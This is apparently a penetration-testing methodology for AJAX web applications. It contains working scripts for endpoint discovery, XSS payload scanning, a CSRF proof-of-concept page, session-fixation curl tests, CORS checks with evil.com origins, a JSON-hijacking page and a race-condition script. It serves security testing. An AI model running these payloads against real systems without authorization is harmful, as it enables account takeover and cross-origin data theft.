# AJAX Penetration Testing Methodology

## Pre-Assessment Setup

### 1. **Tools Required**
```bash
# Browser Tools
- Burp Suite Professional/Community
- OWASP ZAP
- Browser Developer Tools (Chrome/Firefox)

# Command Line Tools
- curl
- wget
- jq (JSON processor)
- xmllint

# Browser Extensions
- Postman
- Tamper Data
- Web Developer Tools
```

### 2. **Environment Configuration**
```bash
# Configure proxy settings
export http_proxy=http://127.0.0.1:8080
export https_proxy=http://127.0.0.1:8080

# Disable certificate verification for testing
curl -k --proxy http://127.0.0.1:8080
```

## Phase 1: Reconnaissance & Discovery

### 1.1 **Identify AJAX Endpoints**

#### Browser Developer Tools Method
```javascript
// Monitor network activity in browser console
// 1. Open Developer Tools (F12)
// 2. Navigate to Network tab
// 3. Filter by XHR/Fetch requests
// 4. Interact with the application
// 5. Document all AJAX endpoints

// Extract endpoints programmatically
var ajaxCalls = [];
var originalXHR = window.XMLHttpRequest;
window.XMLHttpRequest = function() {
    var xhr = new originalXHR();
    var originalOpen = xhr.open;
    xhr.open = function(method, url) {
        ajaxCalls.push({method: method, url: url, timestamp: new Date()});
        console.log('AJAX Call:', method, url);
        return originalOpen.apply(this, arguments);
    };
    return xhr;
};

// Log all discovered endpoints
console.table(ajaxCalls);
```

#### Automated Discovery Script
```bash
#!/bin/bash
# ajax_discovery.sh - Discover AJAX endpoints

TARGET_URL="$1"
OUTPUT_FILE="ajax_endpoints.txt"

echo "Discovering AJAX endpoints for: $TARGET_URL"

# Spider the application with Burp Suite API
curl -X POST "http://127.0.0.1:1337/v0.1/spider" \
  -H "Content-Type: application/json" \
  -d "{\"baseUrl\":\"$TARGET_URL\"}"

# Extract XHR requests from proxy history
curl -X GET "http://127.0.0.1:1337/v0.1/proxy/history" | \
  jq '.[] | select(.request.method != "GET" or (.request.url | contains("api") or contains("ajax")))' \
  > "$OUTPUT_FILE"

echo "AJAX endpoints saved to $OUTPUT_FILE"
```

### 1.2 **JavaScript Code Analysis**
```bash
#!/bin/bash
# js_analysis.sh - Analyze JavaScript for AJAX patterns

DOMAIN="$1"

# Download and analyze JavaScript files
wget -r -l1 -H -t1 -nd -N -np -A.js -erobots=off "$DOMAIN"

# Search for AJAX patterns
echo "=== AJAX Patterns Found ==="
grep -r "\.ajax\|XMLHttpRequest\|fetch(" *.js | head -20

echo "=== API Endpoints Found ==="
grep -ro "api/[^'\"]*" *.js | sort -u

echo "=== Potential Vulnerabilities ==="
grep -r "innerHTML\|eval\|document.write" *.js | head -10
```

## Phase 2: Vulnerability Assessment

### 2.1 **Cross-Site Scripting (XSS) Testing**

#### Manual Testing Payloads
```javascript
// Basic XSS payloads for AJAX parameters
var xssPayloads = [
    "<script>alert('XSS')</script>",
    "javascript:alert('XSS')",
    "<img src=x onerror=alert('XSS')>",
    "';alert('XSS');//",
    "\"><script>alert('XSS')</script>",
    "<svg onload=alert('XSS')>",
    "{{7*7}}",  // Template injection
    "${7*7}",   // EL injection
];

// Test each parameter with XSS payloads
function testXSS(endpoint, parameters) {
    xssPayloads.forEach(payload => {
        Object.keys(parameters).forEach(param => {
            var testData = {...parameters};
            testData[param] = payload;
            
            fetch(endpoint, {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify(testData)
            }).then(response => response.text())
              .then(data => {
                  if (data.includes(payload)) {
                      console.log(`XSS found in ${param}: ${payload}`);
                  }
              });
        });
    });
}
```

#### Automated XSS Testing Script
```python
#!/usr/bin/env python3
# ajax_xss_test.py

import requests
import json
from urllib.parse import urljoin

class AjaxXSSScanner:
    def __init__(self, base_url, proxy=None):
        self.base_url = base_url
        self.session = requests.Session()
        if proxy:
            self.session.proxies = {'http': proxy, 'https': proxy}
        
        self.xss_payloads = [
            "<script>alert('XSS')</script>",
            "javascript:alert('XSS')",
            "<img src=x onerror=alert('XSS')>",
            "';alert('XSS');//",
            "\"><script>alert('XSS')</script>",
            "<svg onload=alert('XSS')>",
            "{{7*7}}",
            "${7*7}",
        ]
    
    def test_endpoint(self, endpoint, method='POST', params=None):
        vulnerabilities = []
        
        for payload in self.xss_payloads:
            if params:
                for param in params:
                    test_params = params.copy()
                    test_params[param] = payload
                    
                    try:
                        response = self.session.request(
                            method, 
                            urljoin(self.base_url, endpoint),
                            json=test_params if method == 'POST' else None,
                            params=test_params if method == 'GET' else None
                        )
                        
                        if payload in response.text:
                            vulnerabilities.append({
                                'endpoint': endpoint,
                                'parameter': param,
                                'payload': payload,
                                'method': method
                            })
                    except Exception as e:
                        print(f"Error testing {endpoint}: {e}")
        
        return vulnerabilities

# Usage example
if __name__ == "__main__":
    scanner = AjaxXSSScanner("https://target.com", proxy="http://127.0.0.1:8080")
    
    # Test common endpoints
    endpoints = [
        ("/api/search", "POST", {"query": "test", "type": "user"}),
        ("/api/comment", "POST", {"content": "test", "postId": "1"}),
        ("/api/profile", "POST", {"name": "test", "bio": "test"})
    ]
    
    for endpoint, method, params in endpoints:
        vulns = scanner.test_endpoint(endpoint, method, params)
        for vuln in vulns:
            print(f"XSS FOUND: {vuln}")
```

### 2.2 **CSRF Testing**

#### CSRF Test Generator
```html
<!-- csrf_test.html - Generate CSRF PoC -->
<!DOCTYPE html>
<html>
<head>
    <title>CSRF Test Generator</title>
</head>
<body>
    <h2>AJAX CSRF Test</h2>
    
    <script>
    // Test for CSRF protection on AJAX endpoints
    function testCSRF(endpoint, method, data) {
        // Test 1: Simple cross-origin request
        fetch(endpoint, {
            method: method,
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify(data),
            credentials: 'include'  // Include cookies
        }).then(response => {
            console.log('CSRF Test Result:', response.status);
            if (response.ok) {
                console.log('POTENTIAL CSRF VULNERABILITY!');
            }
        }).catch(error => {
            console.log('CSRF blocked or error:', error);
        });
        
        // Test 2: Form-based CSRF
        var form = document.createElement('form');
        form.method = method;
        form.action = endpoint;
        
        Object.keys(data).forEach(key => {
            var input = document.createElement('input');
            input.type = 'hidden';
            input.name = key;
            input.value = data[key];
            form.appendChild(input);
        });
        
        document.body.appendChild(form);
        // Uncomment to auto-submit: form.submit();
    }
    
    // Example usage
    testCSRF('https://target.com/api/transfer', 'POST', {
        'amount': '1000',
        'to_account': 'attacker@evil.com'
    });
    </script>
</body>
</html>
```

### 2.3 **Authentication & Authorization Testing**

#### Session Testing Script
```bash
#!/bin/bash
# session_test.sh - Test session handling in AJAX

TARGET_URL="$1"
ENDPOINT="$2"

echo "Testing session handling for: $ENDPOINT"

# Test 1: Request without session
echo "=== Test 1: No Session ==="
curl -X POST "$TARGET_URL$ENDPOINT" \
  -H "Content-Type: application/json" \
  -d '{"test": "data"}' \
  -w "Status: %{http_code}\n"

# Test 2: Request with invalid session
echo "=== Test 2: Invalid Session ==="
curl -X POST "$TARGET_URL$ENDPOINT" \
  -H "Content-Type: application/json" \
  -H "Cookie: session_id=invalid123" \
  -d '{"test": "data"}' \
  -w "Status: %{http_code}\n"

# Test 3: Session fixation
echo "=== Test 3: Session Fixation ==="
curl -X POST "$TARGET_URL$ENDPOINT" \
  -H "Content-Type: application/json" \
  -H "Cookie: session_id=attacker_controlled_session" \
  -d '{"test": "data"}' \
  -w "Status: %{http_code}\n"
```

### 2.4 **CORS Misconfiguration Testing**

#### CORS Testing Tool
```python
#!/usr/bin/env python3
# cors_test.py

import requests
from urllib.parse import urlparse

def test_cors(target_url, endpoints):
    """Test CORS configuration for security issues"""
    
    dangerous_origins = [
        "null",
        "http://evil.com",
        "https://evil.com",
        target_url + ".evil.com",
        "http://localhost",
        "*"
    ]
    
    results = []
    
    for endpoint in endpoints:
        url = target_url + endpoint
        
        for origin in dangerous_origins:
            headers = {
                'Origin': origin,
                'Access-Control-Request-Method': 'POST',
                'Access-Control-Request-Headers': 'Content-Type'
            }
            
            # Preflight request
            response = requests.options(url, headers=headers)
            
            cors_headers = {
                'access-control-allow-origin': response.headers.get('Access-Control-Allow-Origin'),
                'access-control-allow-credentials': response.headers.get('Access-Control-Allow-Credentials'),
                'access-control-allow-methods': response.headers.get('Access-Control-Allow-Methods')
            }
            
            # Check for dangerous configurations
            if cors_headers['access-control-allow-origin']:
                if (cors_headers['access-control-allow-origin'] == '*' and 
                    cors_headers['access-control-allow-credentials'] == 'true'):
                    results.append({
                        'vulnerability': 'CRITICAL: Wildcard origin with credentials',
                        'endpoint': endpoint,
                        'origin': origin,
                        'details': cors_headers
                    })
                elif cors_headers['access-control-allow-origin'] == origin:
                    results.append({
                        'vulnerability': 'Accepts arbitrary origin',
                        'endpoint': endpoint,
                        'origin': origin,
                        'details': cors_headers
                    })
    
    return results

# Usage
if __name__ == "__main__":
    target = "https://example.com"
    endpoints = ["/api/user", "/api/data", "/api/admin"]
    
    vulnerabilities = test_cors(target, endpoints)
    for vuln in vulnerabilities:
        print(f"CORS Issue: {vuln}")
```

## Phase 3: Exploitation & Impact Assessment

### 3.1 **JSON Hijacking Test**
```html
<!-- json_hijacking_test.html -->
<!DOCTYPE html>
<html>
<head>
    <title>JSON Hijacking Test</title>
</head>
<body>
    <script>
    // Override Array constructor to capture JSON data
    var capturedData = [];
    
    Array = function() {
        capturedData.push(arguments);
        console.log('Captured JSON data:', arguments);
    };
    
    // Load vulnerable JSON endpoint
    var script = document.createElement('script');
    script.src = 'https://target.com/api/sensitive-data.json';
    document.head.appendChild(script);
    
    setTimeout(() => {
        console.log('All captured data:', capturedData);
    }, 2000);
    </script>
</body>
</html>
```

### 3.2 **Race Condition Testing**
```python
#!/usr/bin/env python3
# race_condition_test.py

import requests
import threading
import time

def race_condition_test(url, data, num_threads=10):
    """Test for race conditions in AJAX endpoints"""
    
    results = []
    
    def make_request():
        try:
            response = requests.post(url, json=data)
            results.append({
                'status': response.status_code,
                'response': response.text[:100],  # First 100 chars
                'timestamp': time.time()
            })
        except Exception as e:
            results.append({'error': str(e), 'timestamp': time.time()})
    
    # Create and start threads
    threads = []
    for i in range(num_threads):
        thread = threading.Thread(target=make_request)
        threads.append(thread)
    
    # Start all threads simultaneously
    start_time = time.time()
    for thread in threads:
        thread.start()
    
    # Wait for completion
    for thread in threads:
        thread.join()
    
    end_time = time.time()
    
    print(f"Race condition test completed in {end_time - start_time:.2f} seconds")
    print(f"Total requests: {len(results)}")
    
    # Analyze results for inconsistencies
    status_codes = [r.get('status') for r in results if 'status' in r]
    unique_responses = set([r.get('response') for r in results if 'response' in r])
    
    if len(set(status_codes)) > 1:
        print("POTENTIAL RACE CONDITION: Inconsistent status codes")
    
    if len(unique_responses) > 1:
        print("POTENTIAL RACE CONDITION: Different responses")
    
    return results

# Example usage
if __name__ == "__main__":
    test_data = {
        "action": "purchase",
        "item_id": "123",
        "quantity": 1
    }
    
    results = race_condition_test("https://target.com/api/purchase", test_data)
    print(f"Results: {results}")
```

## Phase 4: Reporting & Documentation

### 4.1 **Vulnerability Report Template**
```markdown
# AJAX Security Assessment Report

## Executive Summary
- Total AJAX endpoints tested: X
- Critical vulnerabilities: X
- High-risk vulnerabilities: X
- Medium-risk vulnerabilities: X

## Detailed Findings

### [CRITICAL] Cross-Site Scripting in User Profile API
**Endpoint:** /api/profile/update  
**Method:** POST  
**Parameter:** bio  
**Payload:** `<script>alert('XSS')</script>`  
**Impact:** Account takeover, data theft  
**Evidence:** [Screenshot/Response]  

### [HIGH] CORS Misconfiguration
**Endpoint:** /api/sensitive-data  
**Issue:** Wildcard origin with credentials enabled  
**Impact:** Cross-origin data theft  
**Recommendation:** Implement specific origin whitelist  

## Remediation Priorities
1. Fix XSS vulnerabilities immediately
2. Review and fix CORS configuration
3. Implement CSRF protection
4. Add rate limiting for race condition prevention
```

This comprehensive methodology provides you with systematic approaches to test AJAX security vulnerabilities. Each phase builds upon the previous one, ensuring thorough coverage of potential attack vectors.
